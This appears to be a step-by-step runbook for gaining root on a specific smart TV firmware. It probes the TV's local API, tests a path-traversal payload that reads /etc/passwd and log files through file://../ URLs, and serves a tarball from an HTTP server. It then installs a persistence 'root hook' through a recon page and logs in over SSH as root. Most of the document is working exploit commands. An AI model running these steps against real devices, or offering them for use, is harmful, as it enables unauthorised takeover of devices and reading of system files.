# Sequential Root Tests for 55A60QUV V0000.09.60L.Q0623

**RUN THESE STEPS IN ORDER — THEY COULD NOT BE RUN AUTOMATICALLY**

---

## STEP 0: Prepare the server

```bash
cd /home/profgabriel/alvidaa

# Create test stubs (these are NOT functional binaries!)
chmod +x docs/models/55A60QUV/V0000.09.60L.Q0623/tests/legacy/tools/create_tvtools.sh
./docs/models/55A60QUV/V0000.09.60L.Q0623/tests/legacy/tools/create_tvtools.sh /tmp/tvtools_build ~/tvtools.tar.gz

# Show what will be served
ls -la ~/tvtools.tar.gz
```

---

## STEP 1: Check connectivity to the TV

```bash
# Check whether the TV responds
curl -s --connect-timeout 5 http://192.168.15.99:8770/api/health 2>&1

# Check whether root SSH is already available
nc -zv 192.168.15.99 2222 2>&1
```

**Expected results:**
- TV online → JSON with status
- Port 2222 closed → no root access (or, if open, root access may already be available)

---

## STEP 2: Start an HTTP server for `tvtools.tar.gz`

```bash
# In a separate terminal, start the server
cd /home/profgabriel/alvidaa
python3 -m http.server 4444 --bind 192.168.15.99 &
SERVER_PID=$!
echo "Server PID: $SERVER_PID"
```

---

## STEP 3: Test whether `../` traversal works

```bash
# Test access to an existing file
curl -s "http://192.168.15.99:8770/api/open?url=file://../etc/passwd" 2>&1 | head -20
```

**If it returns the contents of `/etc/passwd` → traversal WORKS**
**If it returns an error → traversal is BLOCKED**

---

## STEP 4: Install the hook (modified)

```bash
# On the TV, open the modified file:
# Do not use the legacy root-hook installer; it is intentionally excluded.

# OR use the original recon.html page:
# http://192.168.15.99:8770/recon.html
# Click "INSTALL ROOT HOOK"
```

---

## STEP 5: Check hook logs

After clicking, open this on the TV:

```bash
# Read the log through recon.html
curl -s "http://192.168.15.99:8770/api/open?url=file://../var/local/otaTest.log" 2>&1
```

---

## STEP 6: Reboot and final verification

```bash
# 1. Unplug the TV for 10 seconds
# 2. Turn it back on
# 3. Wait for startup to finish

# 4. Test SSH
ssh -p 2222 -i server/keys/tv_root_ed25519 root@192.168.15.99

# If it works → ROOT ACCESS OBTAINED!
```

---

## Cleanup

```bash
# Stop the HTTP server
pkill -f "http.server 4444"

# To remove the hook, if needed:
# Open recon.html and remove /var/local/otaTest.sh
```

---

## Risks

| Risk | Probability | Impact |
|------|-------------|---------|
| Traversal is blocked | **HIGH** | No damage |
| Fetch fails | MEDIUM | No damage |
| Bricking | LOW | Recover with a power cycle |

**⚠️ This method was tested on firmware 09.01O.P0813, not 09.60L.Q0623!**
